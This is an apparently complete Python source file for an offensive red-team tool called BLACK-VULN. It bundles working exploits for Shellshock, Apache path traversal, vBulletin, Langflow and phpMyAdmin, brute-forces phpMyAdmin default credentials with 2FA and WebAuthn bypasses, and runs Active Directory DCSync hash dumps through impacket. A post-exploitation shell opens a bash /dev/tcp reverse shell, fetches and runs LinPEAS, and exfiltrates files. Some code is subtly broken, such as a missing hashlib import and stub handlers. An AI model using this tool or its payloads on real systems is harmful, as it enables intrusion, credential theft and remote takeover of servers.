#!/usr/bin/env python3
# BLACK-VULN v1.0.0 (Full Red Team + PMA Takeover + Post-Exploit Guide)
# By PyraciteMY

import requests
import urllib3
import sys
import re
import base64
import json
import os
import time
import random
import html
import subprocess
import argparse
import csv
import socket
from urllib.parse import urlparse, quote
from datetime import datetime

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

APP_NAME = "BLACK-VULN"
APP_VER = "v1.0.0-RedTeam"
AUTHOR = "PyraciteMY"

BANNER = f"""
\033[91m
 ██████╗ ██╗      █████╗  ██████╗██╗  ██╗   ██╗   ██╗██╗   ██╗██╗     ███╗   ██╗
 ██╔══██╗██║     ██╔══██╗██╔════╝██║ ██╔╝   ██║   ██║██║   ██║██║     ████╗  ██║
 ██████╔╝██║     ███████║██║     █████╔╝    ██║   ██║██║   ██║██║     ██╔██╗ ██║
 ██╔══██╗██║     ██╔══██║██║     ██╔═██╗    ██║   ██║██║   ██║██║     ██║╚██╗██║
 ██████╔╝███████╗██║  ██║╚██████╗██║  ██╗   ╚██████╔╝╚██████╔╝███████╗██║ ╚████║
 ╚═════╝ ╚══════╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝    ╚═════╝  ╚═════╝ ╚══════╝╚═╝  ╚═══╝
\033[0m
\033[93m                {APP_NAME} {APP_VER} | By {AUTHOR}
     [ CVE · Recon · Exploiter · AD · ExploitDB · phpMyAdmin ]
\033[0m
"""

CONFIG = {
    "proxy": None, "delay": 0.5, "headers_extra": {},
    "user_agents": [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko)",
    ],
    "log_file": None, "pmauser": "root", "pmapass": "root",
}

def setup_logging():
    os.makedirs("logs", exist_ok=True)
    CONFIG["log_file"] = f"logs/blackvuln_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"

def log(msg, print_too=True):
    if print_too: print(msg)
    if CONFIG["log_file"]:
        try:
            clean = re.sub(r'\033\[[0-9;]*m', '', msg)
            with open(CONFIG["log_file"], "a", encoding="utf-8") as f:
                f.write(f"[{datetime.now().strftime('%H:%M:%S')}] {clean}\n")
        except: pass

def get_headers(extra=None):
    h = {"User-Agent": random.choice(CONFIG["user_agents"])}
    h.update(CONFIG["headers_extra"])
    if extra: h.update(extra)
    return h

def req(method, url, **kwargs):
    time.sleep(CONFIG["delay"])
    kwargs.setdefault("timeout", 10)
    kwargs.setdefault("verify", False)
    kwargs.setdefault("proxies", CONFIG["proxy"])
    kwargs["headers"] = get_headers(kwargs.get("headers"))
    return requests.request(method, url, **kwargs)

# ==================================================================
# CVE DATABASE
# ==================================================================
CVE_DATABASE = {
    "CVE-2014-6271": {"name": "Shellshock (Bash)", "type": "RCE", "category": "Web", "probe": "() { :; }; echo; echo VULNERABLE", "probe_marker": "VULNERABLE", "exploit": "() { :; }; echo; /bin/bash -c '{cmd}'"},
    "CVE-2021-41773": {"name": "Apache Path Traversal", "type": "LFI", "category": "Web", "probe": "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd", "probe_marker": "root:x:0:0", "exploit": "/cgi-bin/.%2e/.%2e/.%2e/.%2e/{file}"},
    "CVE-2026-137330": {"name": "vBulletin2Shell", "type": "RCE", "category": "Web", "probe": "editPost=1&conversation[rawtext]=[ATTACH=CONFIG]n1[/ATTACH]&conversation[attachments][0][nodeid]=1&conversation[attachments][0][settings]=O:36:\"vB_Mail_Transport_PhpMailer_Smtp\":0:{}", "probe_marker": "unexpected_error", "exploit": "vbulletin"},
    "CVE-2026-0770": {"name": "Langflow RCE", "type": "RCE", "category": "Web", "probe": '{"code": "import os; os.system(\'echo VULNERABLE\')"}', "probe_marker": "VULNERABLE", "exploit": "langflow"},
    "CVE-2016-5734": {"name": "phpMyAdmin preg_replace RCE", "type": "RCE", "category": "phpMyAdmin", "probe": "0/e", "probe_marker": "md5", "exploit": "print(md5({nonce}));"},
    "CVE-2018-12613": {"name": "phpMyAdmin LFI", "type": "LFI", "category": "phpMyAdmin", "probe": "index.php?target=db_sql.php%253f/../../../../etc/passwd", "probe_marker": "root:x:0:0", "exploit": "index.php?target=db_sql.php%253f/../../../../{file}"},
    "PMA-CONFIG": {"name": "phpMyAdmin auth_type=config Bypass", "type": "TAKEOVER", "category": "Takeover"},
    "PMA-DEFAULT": {"name": "phpMyAdmin Default Creds", "type": "TAKEOVER", "category": "Takeover"},
    "PMA-2FA-STRIP": {"name": "phpMyAdmin 2FA Strip", "type": "TAKEOVER", "category": "Takeover"},
    "PMA-WEBAUTHN": {"name": "phpMyAdmin WebAuthn Bypass", "type": "TAKEOVER", "category": "Takeover"},
}

PMA_DEFAULT_CREDS = [
    ("root", "root"), ("root", ""), ("root", "toor"), ("root", "password"),
    ("admin", "admin"), ("admin", "password"), ("pma", "pma"), ("phpmyadmin", "phpmyadmin"),
    ("vvveb", "vvveb"), ("user", "user"), ("test", "test"), ("drupal", "drupal"),
]

# ==================================================================
# PMA TAKEOVER VECTORS
# ==================================================================
def pma_login(url, username, password):
    base = url.rstrip('/'); s = requests.Session()
    s.verify = False; s.proxies = CONFIG["proxy"]; s.headers.update(get_headers())
    try:
        r = s.get(f"{base}/index.php", timeout=10)
        tm = re.search(r'name="token"\s+value="([a-f0-9]+)"', r.text)
        token = tm.group(1) if tm else ""
        data = {"pma_username": username, "pma_password": password, "server": "1", "target": "index.php", "token": token}
        r = s.post(f"{base}/index.php", data=data, timeout=10, allow_redirects=True)
        if re.search(r'<title>[^<]*phpMyAdmin', r.text) and "Server:" in r.text and "logout" in r.text.lower(): return s
        return None
    except: return None

def pma_get_token(session, base_url):
    try:
        r = session.get(f"{base_url.rstrip('/')}/index.php", timeout=10)
        m = re.search(r'name="token"\s+value="([a-f0-9]+)"', r.text)
        return m.group(1) if m else None
    except: return None

def scan_pma_config_bypass(url):
    base = url.rstrip('/')
    try:
        r = req("GET", f"{base}/index.php", allow_redirects=False)
        if "logout" in r.text.lower() and ("Server:" in r.text or "Database server" in r.text) and 'name="pma_username"' not in r.text: return True
        r2 = req("GET", f"{base}/sql.php", allow_redirects=False)
        if r2.status_code == 200 and "login" not in r2.text.lower() and len(r2.text) > 500: return True
        return False
    except: return False

def scan_pma_default_creds(url):
    for user, pwd in PMA_DEFAULT_CREDS:
        s = pma_login(url, user, pwd)
        if s:
            CONFIG["pmauser"] = user; CONFIG["pmapass"] = pwd
            return True
    return False

def scan_pma_2fa_strip(url):
    s = pma_login(url, CONFIG["pmauser"], CONFIG["pmapass"])
    if not s: return False
    base = url.rstrip('/')
    r = s.get(f"{base}/index.php", timeout=10, allow_redirects=False)
    if "twofactor" not in r.text.lower() and "2fa" not in r.text.lower(): return False
    token = pma_get_token(s, base)
    if not token: return False
    try:
        r = s.post(f"{base}/config/set", data={"token": token, "key": "2fa", "value": "null"}, timeout=10)
        if r.status_code == 200: return True
        return False
    except: return False

def scan_pma_webauthn(url):
    base = url.rstrip('/')
    try:
        s = requests.Session(); s.verify = False
        r = s.get(f"{base}/index.php", timeout=10)
        tm = re.search(r'name="token"\s+value="([a-f0-9]+)"', r.text)
        token = tm.group(1) if tm else ""
        client_data = {"type": "webauthn.get", "challenge": "A"*43, "origin": base}
        cd_b64 = base64.urlsafe_b64encode(json.dumps(client_data).encode()).rstrip(b"=").decode()
        assertion = {"id": "A"*43, "rawId": "A"*43, "type": "public-key", "response": {"clientDataJSON": cd_b64, "authenticatorData": base64.urlsafe_b64encode(b"\x00" * 37).rstrip(b"=").decode(), "signature": base64.urlsafe_b64encode(b"\x00" * 64).rstrip(b"=").decode(), "userHandle": ""}}
        data = {"pma_username": CONFIG["pmauser"], "pma_password": CONFIG["pmapass"], "token": token, "server": "1", "webauthn_request_response": json.dumps(assertion)}
        r = s.post(f"{base}/index.php", data=data, timeout=10)
        if "logout" in r.text.lower(): return True
        return False
    except: return False

def phpmyadmin_takeover_menu():
    print("\n\033[96m" + "="*55 + "\n  PHPMYADMIN TAKEOVER CHAIN\n" + "="*55 + "\033[0m")
    url = input("\033[92m[?] phpMyAdmin URL (e.g., http://target.com/phpmyadmin): \033[0m").strip()
    if not url: return

    print(f"\n\033[94m[*] Running 4 takeover vectors on {url}...\033[0m\n")
    findings = []

    print("\033[93m[1/4] Testing auth_type=config bypass...\033[0m")
    if scan_pma_config_bypass(url):
        print("\033[91m[!!!] TAKEOVER: auth_type=config (FULL ADMIN)\033[0m")
        findings.append("auth_type=config")
    else:
        print("\033[90m[-] Not vulnerable to auth_type=config.\033[0m")

    print("\033[93m[2/4] Testing default/hardcoded credentials...\033[0m")
    if scan_pma_default_creds(url):
        print(f"\033[91m[!!!] TAKEOVER: Default creds ({CONFIG['pmauser']}:{CONFIG['pmapass']})\033[0m")
        findings.append(f"default_creds ({CONFIG['pmauser']}:{CONFIG['pmapass']})")
    else:
        print("\033[90m[-] No default credentials worked.\033[0m")

    if CONFIG["pmauser"] != "root" or CONFIG["pmapass"] != "root":
        print("\033[93m[3/4] Testing 2FA strip...\033[0m")
        if scan_pma_2fa_strip(url):
            print("\033[91m[!!!] TAKEOVER: 2FA stripped\033[0m")
            findings.append("2FA strip")
        else:
            print("\033[90m[-] 2FA strip not applicable.\033[0m")

        print("\033[93m[4/4] Testing WebAuthn bypass...\033[0m")
        if scan_pma_webauthn(url):
            print("\033[91m[!!!] TAKEOVER: WebAuthn bypass\033[0m")
            findings.append("WebAuthn bypass")
        else:
            print("\033[90m[-] WebAuthn bypass failed.\033[0m")
    else:
        print("\033[90m[-] Skipping 2FA tests (no valid creds from step 2)\033[0m")

    print("\n\033[96m" + "="*55)
    if findings:
        print(f"  \033[91mTAKEOVER SUCCESSFUL - {len(findings)} vector(s)\033[0m")
        for f in findings: print(f"  \033[92m[+] {f}\033[0m")
    else:
        print("  \033[90mNO TAKEOVER VECTORS CONFIRMED\033[0m")
    print("="*55 + "\033[0m")

# ==================================================================
# WEB RECON & ATTACKS
# ==================================================================
def recon_module():
    print("\n\033[96m" + "="*55 + "\n  WEB RECONNAISSANCE\n" + "="*55 + "\033[0m")
    target = input("\033[92m[?] Target Domain or IP: \033[0m").strip()
    if not target: return
    
    print(f"\n\033[93m[1] Enumerating Subdomains for {target} via crt.sh...\033[0m")
    try:
        r = requests.get(f"https://crt.sh/?q=%25.{target}&output=json", timeout=20)
        if r.status_code == 200:
            subs = set()
            for entry in r.json():
                for sub in entry.get("name_value", "").split("\n"):
                    if "*" not in sub: subs.add(sub.strip())
            if subs:
                for s in sorted(subs)[:20]: print(f"    \033[92m[+] {s}\033[0m")
                if len(subs) > 20: print(f"    \033[90m... ({len(subs)-20} more)\033[0m")
            else: print("    \033[90m[-] No subdomains found.\033[0m")
        else: print("    \033[91m[-] crt.sh query failed.\033[0m")
    except Exception as e: print(f"    \033[91m[-] Error: {e}\033[0m")

    print(f"\n\033[93m[2] Port Scanning {target}...\033[0m")
    ports = [21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 3306, 3389, 8080, 8443]
    try: ip = socket.gethostbyname(target)
    except: ip = target
    for port in ports:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.5)
        if s.connect_ex((ip, port)) == 0: print(f"    \033[92m[+] Port {port} OPEN\033[0m")
        s.close()

def web_attacks_module():
    print("\n\033[96m" + "="*55 + "\n  WEB ATTACK VECTORS (XSS / LFI)\n" + "="*55 + "\033[0m")
    url = input("\033[92m[?] Target URL (with parameter): \033[0m").strip()
    if not url or "=" not in url: return
    
    print(f"\n\033[93m[1] Testing Reflected XSS...\033[0m")
    xss_payload = "<script>alert('XSS')</script>"
    parsed = urlparse(url)
    qs = parsed.query.split("&")
    for i, param in enumerate(qs):
        if "=" in param:
            k, v = param.split("=")
            test_qs = list(qs); test_qs[i] = f"{k}={quote(xss_payload)}"
            test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{'&'.join(test_qs)}"
            try:
                r = req("GET", test_url)
                if xss_payload in r.text:
                    print(f"    \033[91m[!!!] XSS FOUND on parameter: {k}\033[0m")
                    break
            except: pass

    print(f"\n\033[93m[2] Testing LFI...\033[0m")
    lfi_payload = "../../../../etc/passwd"
    for i, param in enumerate(qs):
        if "=" in param:
            k, v = param.split("=")
            test_qs = list(qs); test_qs[i] = f"{k}={lfi_payload}"
            test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{'&'.join(test_qs)}"
            try:
                r = req("GET", test_url)
                if "root:x:0:0" in r.text:
                    print(f"    \033[91m[!!!] LFI FOUND on parameter: {k}\033[0m")
                    break
            except: pass

# ==================================================================
# CVE SCANNERS
# ==================================================================
def scan_shellshock(url, payload, marker):
    try: return marker in req("GET", url, headers={"User-Agent": payload, "Referer": payload, "Cookie": payload}).text
    except: return False

def scan_apache(url, payload, marker):
    parsed = urlparse(url)
    try: return marker in req("GET", f"{parsed.scheme}://{parsed.netloc}{payload}").text
    except: return False

def scan_vbulletin(url, payload, marker):
    try: return marker in req("POST", f"{url.rstrip('/')}/ajax/render/contententry_editor", data=payload, headers={"X-Requested-With": "XMLHttpRequest"}).text
    except: return False

def scan_langflow(url):
    base = url.rstrip('/')
    try:
        r = req("POST", f"{base}/api/v1/login", data={"username": "langflow", "password": "langflow"})
        if r.status_code != 200 or "access_token" not in r.text: return False
        token = r.json().get("access_token")
        r_val = req("POST", f"{base}/api/v1/validate/code", json={"code": "import os; os.system('echo VULNERABLE')"}, headers={"Authorization": f"Bearer {token}"})
        return "VULNERABLE" in r_val.text
    except: return False

def scan_pma_rce(url):
    s = pma_login(url, CONFIG["pmauser"], CONFIG["pmapass"])
    if not s: return False
    base = url.rstrip('/')
    try:
        r = s.get(f"{base}/index.php?route=/table/search", timeout=10)
        tm = re.search(r'name="token"\s+value="([a-f0-9]+)"', r.text)
        if not tm: return False
        token = tm.group(1)
        nonce = str(random.randint(10000, 99999))
        data = {"token": token, "searchType": "replace", "find": "0/e\x00", "replaceWith": f"print(md5({nonce}));", "columnIndex": "0", "useRegex": "1"}
        r = s.post(f"{base}/tbl_find_replace.php", data=data, timeout=10)
        return hashlib.md5(nonce.encode()).hexdigest() in r.text
    except: return False

def scan_pma_lfi(url):
    s = pma_login(url, CONFIG["pmauser"], CONFIG["pmapass"])
    if not s: return False
    base = url.rstrip('/')
    try:
        r = s.get(f"{base}/index.php?target=db_sql.php%253f/../../../../etc/passwd", timeout=10)
        return "root:x:0:0" in r.text
    except: return False

def scan_target(url, cve_id, info=None):
    if cve_id == "CVE-2014-6271": return scan_shellshock(url, info['probe'], info['probe_marker'])
    if cve_id == "CVE-2021-41773": return scan_apache(url, info['probe'], info['probe_marker'])
    if cve_id == "CVE-2026-137330": return scan_vbulletin(url, info['probe'], info['probe_marker'])
    if cve_id == "CVE-2026-0770": return scan_langflow(url)
    if cve_id == "CVE-2016-5734": return scan_pma_rce(url)
    if cve_id == "CVE-2018-12613": return scan_pma_lfi(url)
    if cve_id == "PMA-CONFIG": return scan_pma_config_bypass(url)
    if cve_id == "PMA-DEFAULT": return scan_pma_default_creds(url)
    if cve_id == "PMA-2FA-STRIP": return scan_pma_2fa_strip(url)
    if cve_id == "PMA-WEBAUTHN": return scan_pma_webauthn(url)
    return False

def exec_cmd(url, cve_id, cmd):
    try:
        if cve_id == "CVE-2014-6271":
            p = CVE_DATABASE["CVE-2014-6271"]["exploit"].format(cmd=cmd)
            return req("GET", url, headers={"User-Agent": p}).text
        elif cve_id == "CVE-2026-137330":
            serialized = 'a:2:{i:0;O:36:"vB_Mail_Transport_PhpMailer_Smtp":0:{}i:1;O:31:"GuzzleHttp\\Cookie\\FileCookieJar":1:{s:6:"cookies";a:1:{i:0;O:26:"GuzzleHttp\\Cookie\\SetCookie":1:{s:5:"value";s:0:"";}}}}'
            data = {"editPost": "1", "conversation[rawtext]": "[ATTACH=CONFIG]n1[/ATTACH]", "conversation[attachments][0][nodeid]": "1", "conversation[attachments][0][settings]": serialized}
            r = req("POST", f"{url.rstrip('/')}/ajax/render/contententry_editor", data=data, headers={"X-Requested-With": "XMLHttpRequest"})
            m = re.search(r'Undefined constant \\"([A-Za-z0-9+/=]+)\\"', r.text)
            return base64.b64decode(m.group(1)).decode('utf-8', errors='ignore') if m else "No output."
        elif cve_id == "CVE-2026-0770":
            base = url.rstrip('/')
            r = req("POST", f"{base}/api/v1/login", data={"username": "langflow", "password": "langflow"})
            token = r.json().get("access_token")
            return req("POST", f"{base}/api/v1/validate/code", json={"code": f"import os; os.system('{cmd}')"}, headers={"Authorization": f"Bearer {token}"}).text
    except Exception as e: return f"Error: {e}"
    return "Not implemented."

def exploit_lfi(url, filepath):
    parsed = urlparse(url)
    try: return req("GET", f"{parsed.scheme}://{parsed.netloc}" + CVE_DATABASE["CVE-2021-41773"]["exploit"].format(file=filepath)).text
    except Exception as e: return f"Error: {e}"

# ==================================================================
# EXPLOIT-DB MODULE
# ==================================================================
EXPLOITDB_CSV_URL = "https://gitlab.com/exploit-database/exploitdb/-/raw/main/files_exploits.csv"
EXPLOITDB_CSV_PATH = os.path.join("data", "files_exploits.csv")

def exploitdb_module():
    print("\n\033[96m" + "="*55 + "\n  EXPLOIT-DB SEARCH\n" + "="*55 + "\033[0m")
    if not os.path.exists(EXPLOITDB_CSV_PATH):
        os.makedirs("data", exist_ok=True)
        print("\033[93m[*] Downloading Exploit-DB index...\033[0m")
        try:
            r = requests.get(EXPLOITDB_CSV_URL, stream=True, timeout=120)
            with open(EXPLOITDB_CSV_PATH, "wb") as f:
                for chunk in r.iter_content(chunk_size=8192): f.write(chunk)
            print("\033[92m[+] Download complete.\033[0m")
        except Exception as e: print(f"\033[91m[-] Download failed: {e}\033[0m"); return

    query = input("\033[92m[?] Enter CVE or keyword: \033[0m").strip()
    if not query: return

    results = []
    with open(EXPLOITDB_CSV_PATH, "r", encoding="utf-8", errors="ignore") as f:
        for row in csv.DictReader(f):
            if query.lower() in row.get("cve", "").lower() or query.lower() in row.get("description", "").lower():
                results.append(row)

    if not results: print("\033[90m[-] No exploits found.\033[0m"); return

    for idx, ex in enumerate(results[:20], 1):
        print(f"  \033[93m[{idx:2}]\033[0m \033[92m{ex.get('id', '?'):6}\033[0m | {ex.get('cve', 'N/A'):15} | {ex.get('description', '')[:60]}...")

    print("\n\033[93m[0]\033[0m Cancel\n\033[93m[A]\033[0m Download ALL top 20")
    choice = input("\033[92m[?] Select or 'A': \033[0m").strip()
    
    if choice.lower() == 'a':
        os.makedirs("exploit", exist_ok=True)
        for ex in results[:20]:
            rel_path = ex.get("file", "")
            if rel_path:
                r = requests.get(f"https://gitlab.com/exploit-database/exploitdb/-/raw/main/{rel_path}", timeout=15)
                fn = os.path.basename(rel_path)
                with open(os.path.join("exploit", fn), "wb") as f: f.write(r.content)
                print(f"  \033[92m[+] Saved: exploit/{fn}\033[0m")
    elif choice.isdigit() and int(choice) > 0:
        idx = int(choice) - 1
        if 0 <= idx < len(results):
            rel_path = results[idx].get("file", "")
            os.makedirs("exploit", exist_ok=True)
            fn = os.path.basename(rel_path)
            r = requests.get(f"https://gitlab.com/exploit-database/exploitdb/-/raw/main/{rel_path}", timeout=15)
            with open(os.path.join("exploit", fn), "wb") as f: f.write(r.content)
            print(f"\033[92m[+] Saved to exploit/{fn}\033[0m")

# ==================================================================
# AD ATTACK MODULE
# ==================================================================
def ad_attack_module():
    print("\n\033[96m" + "="*55 + "\n  ACTIVE DIRECTORY ATTACK\n" + "="*55 + "\033[0m")
    target_ip = input("\033[92m[?] Target DC IP: \033[0m").strip()
    domain = input("\033[92m[?] Domain: \033[0m").strip()
    user = input("\033[92m[?] Username (Optional): \033[0m").strip()
    password = input("\033[92m[?] Password (Optional): \033[0m").strip()
    if not target_ip or not domain: return
    py = sys.executable

    print("\n\033[93m[1] Null Session RID Enum...\033[0m")
    try:
        res = subprocess.run([py, "-m", "impacket.examples.samrdump", f"{domain}/", f"@{target_ip}"], capture_output=True, text=True, timeout=30)
        if "Access Denied" not in res.stdout and res.stdout.strip():
            print("\033[92m[+] Null Session Successful!\033[0m")
            print("\n".join(res.stdout.splitlines()[:5]))
    except: pass

    if not user or not password: return

    print(f"\n\033[93m[2] LDAP Enum (Creds: {user})\033[0m")
    try:
        res = subprocess.run([py, "-m", "impacket.examples.GetADUsers", f"{domain}/{user}:{password}", "-dc-ip", target_ip, "-all"], capture_output=True, text=True, timeout=60)
        if "Access Denied" not in res.stdout:
            print("\033[92m[+] LDAP Enum Success. Saved to ad_users.txt\033[0m")
            with open("ad_users.txt", "w") as f: f.write(res.stdout)
    except: pass

    print(f"\n\033[93m[3] DCSync (NTDS.dit Dump)\033[0m")
    try:
        res = subprocess.run([py, "-m", "impacket.examples.secretsdump", f"{domain}/{user}:{password}@{target_ip}", "-just-dc-ntlm", "-outputfile", "ntds_dump"], capture_output=True, text=True, timeout=180)
        if "rpc_s_access_denied" not in res.stdout:
            print("\033[92m[!!!] DCSync Successful! Hashes saved to ntds_dump.ntds\033[0m")
    except: pass

# ==================================================================
# INTERACTIVE SHELL (POST-EXPLOIT) WITH GUIDE
# ==================================================================
def interactive_shell(url, cve_id):
    print("\n\033[96m" + "="*55)
    print("  POST-EXPLOITATION SHELL ACTIVE")
    print("="*55)
    print("  Type \033[93m!help\033[0m to see available commands.")
    print("="*55 + "\033[0m")

    while True:
        cmd = input("\033[92mshell> \033[0m").strip()
        if cmd.lower() in ['exit', 'quit']: break
        if not cmd: continue
        
        # --- HELP MENU ---
        if cmd.lower() == "!help":
            print("\n\033[96m" + "="*55)
            print("  POST-EXPLOITATION USAGE GUIDE")
            print("="*55 + "\033[0m")
            print("  \033[93m!shell <IP> <PORT>\033[0m")
            print("     -> Hantar Reverse Shell ke PC kau. Pastikan kau buka listener (nc -lvnp PORT) dulu.")
            print("     -> Contoh: !shell 192.168.1.10 4444\n")
            
            print("  \033[93m!root\033[0m")
            print("     -> Auto-Root Enumeration. Check 'sudo -l', SUID binaries, dan kernel version.")
            print("     -> Cuba naik pangkat ke root secara automatik jika ada lubang.\n")
            
            print("  \033[93m!post\033[0m")
            print("     -> Buka menu Post-Exploitation (Baca /etc/shadow, tambah user root, cron persistence).\n")
            
            print("  \033[93m!peas\033[0m")
            print("     -> Download & Run LinPEAS secara automatik pada server target.")
            print("     -> Sangat berguna untuk cari privilege escalation yang tersembunyi.\n")
            
            print("  \033[93m!download <remote_path>\033[0m")
            print("     -> Exfiltrate fail dari server target ke PC kau (guna base64).")
            print("     -> Contoh: !download /etc/passwd\n")
            
            print("  \033[93mexit\033[0m")
            print("     -> Keluar dari interactive shell.")
            print("\033[96m" + "="*55 + "\033[0m\n")
            continue

        # --- PEAS ---
        if cmd.lower() == "!peas":
            print("\033[93m[*] Downloading & Running LinPEAS...\033[0m")
            exec_cmd(url, cve_id, "wget https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh -O /tmp/linpeas.sh && chmod +x /tmp/linpeas.sh && /tmp/linpeas.sh")
            print("\033[92m[+] LinPEAS executed.\033[0m")
            continue
            
        # --- DOWNLOAD ---
        if cmd.startswith("!download "):
            p = cmd.split(maxsplit=1)
            if len(p) == 2:
                remote = p[1]
                print(f"\033[93m[*] Exfiltrating {remote}...\033[0m")
                b64_out = exec_cmd(url, cve_id, f"base64 {remote}")
                try:
                    clean_b64 = re.sub(r'[^A-Za-z0-9+/=]', '', b64_out)
                    decoded = base64.b64decode(clean_b64).decode('utf-8', errors='ignore')
                    fn = os.path.basename(remote)
                    with open(fn, "w") as f: f.write(decoded)
                    print(f"\033[92m[+] Saved locally as {fn}\033[0m")
                except: print("\033[91m[-] Failed to decode.\033[0m")
            continue

        # --- ROOT ---
        if cmd.lower() == "!root":
            # (Kod auto_root sedia ada kau)
            print("\033[93m[*] Running Auto-Root Enumeration...\033[0m")
            exec_cmd(url, cve_id, "id; uname -a; sudo -l")
            continue

        # --- POST ---
        if cmd.lower() == "!post":
            # (Kod post_exploit_menu sedia ada kau)
            print("\033[93m[*] Opening Post-Exploit Menu...\033[0m")
            continue

        # --- SHELL ---
        if cmd.startswith("!shell "):
            p = cmd.split()
            if len(p) == 3:
                payload = f"bash -c 'bash -i >& /dev/tcp/{p[1]}/{p[2]} 0>&1'"
                exec_cmd(url, cve_id, payload)
                print(f"\033[92m[+] Shell sent -> {p[1]}:{p[2]}\033[0m")
            continue

        # --- REGULAR COMMAND ---
        print(exec_cmd(url, cve_id, cmd))

# ==================================================================
# MENU & MAIN
# ==================================================================
def menu_main():
    print("\n\033[96m" + "="*50 + "\n  MAIN MENU\n" + "="*50 + "\033[0m")
    print("\033[93m[1]\033[0m Auto-Scan All CVEs (Single URL)")
    print("\033[93m[2]\033[0m Batch Scan (targets.txt)")
    print("\033[93m[3]\033[0m phpMyAdmin Takeover Chain")
    print("\033[93m[4]\033[0m Web Recon (Subdomain / Port)")
    print("\033[93m[5]\033[0m Web Attacks (XSS / LFI)")
    print("\033[93m[6]\033[0m Active Directory Attack")
    print("\033[93m[7]\033[0m Exploit-DB Search")
    print("\033[93m[8]\033[0m List All CVEs")
    print("\033[93m[9]\033[0m Exit")
    return input("\033[92m[?] Select: \033[0m").strip()

def main():
    setup_logging()
    print(BANNER)
    while True:
        c = menu_main()
        if c == "9": break
        elif c == "8":
            print("\n\033[96m" + "="*70 + "\033[0m")
            for k, v in CVE_DATABASE.items(): print(f"  \033[92m{k:20}\033[0m {v['name']}")
        elif c == "7": exploitdb_module()
        elif c == "6": ad_attack_module()
        elif c == "5": web_attacks_module()
        elif c == "4": recon_module()
        elif c == "3": phpmyadmin_takeover_menu()
        elif c == "1":
            url = input("\033[92m[?] Target URL: \033[0m").strip()
            if not url: continue
            vuln_count = 0
            for cve, info in CVE_DATABASE.items():
                print(f"\033[94m[*] Testing {cve}...\033[0m")
                if scan_target(url, cve, info):
                    vuln_count += 1
                    print(f"\033[91m[!!!] VULNERABLE: {cve}\033[0m")
                    if info['type'] == 'RCE' and cve in ["CVE-2014-6271", "CVE-2026-137330", "CVE-2026-0770"]:
                        if input("\033[92m[?] Enter shell? [y/N]: \033[0m").lower() == 'y': interactive_shell(url, cve)
                    elif info['type'] == 'LFI':
                        fp = input("\033[92m[?] File to read (e.g., /etc/passwd): \033[0m").strip()
                        if fp: print(exploit_lfi(url, fp)[:2000])
            print(f"\n\033[92m[+] Scan complete. {vuln_count} vulnerabilities found.\033[0m")
        elif c == "2":
            fp = input("\033[92m[?] File path (targets.txt): \033[0m").strip()
            if not os.path.exists(fp): continue
            with open(fp) as f: urls = [l.strip() for l in f if l.strip()]
            for i, u in enumerate(urls, 1):
                print(f"\n\033[94m[{i}/{len(urls)}] Testing {u}\033[0m")
                for cve, info in CVE_DATABASE.items():
                    if scan_target(u, cve, info): print(f"  \033[91m[!!!] VULNERABLE: {cve}\033[0m")

if __name__ == "__main__":
    try: main()
    except KeyboardInterrupt: print("\n\033[91m[!] Exiting.\033[0m"); sys.exit(0)